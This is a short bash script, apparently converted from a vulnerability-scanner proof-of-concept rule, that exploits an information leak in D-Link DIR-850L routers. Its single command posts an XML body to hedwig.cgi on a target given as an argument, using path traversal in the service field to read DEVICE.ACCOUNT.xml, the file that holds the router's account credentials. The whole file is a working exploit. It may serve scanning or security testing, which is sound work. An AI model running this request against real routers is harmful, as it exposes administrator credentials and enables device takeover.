#!/bin/bash
# Converted from pocs\dlink-850l-info-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/hedwig.cgi" "Content-Type:text/xml" "Cookie:uid=R8tBjwtFc8" "<?xml version=\"1.0\" encoding=\"utf-8\"?><postxml><module><service>../../../htdocs/webinc/getcfg/DEVICE.ACCOUNT.xml</service></module></postxml>"
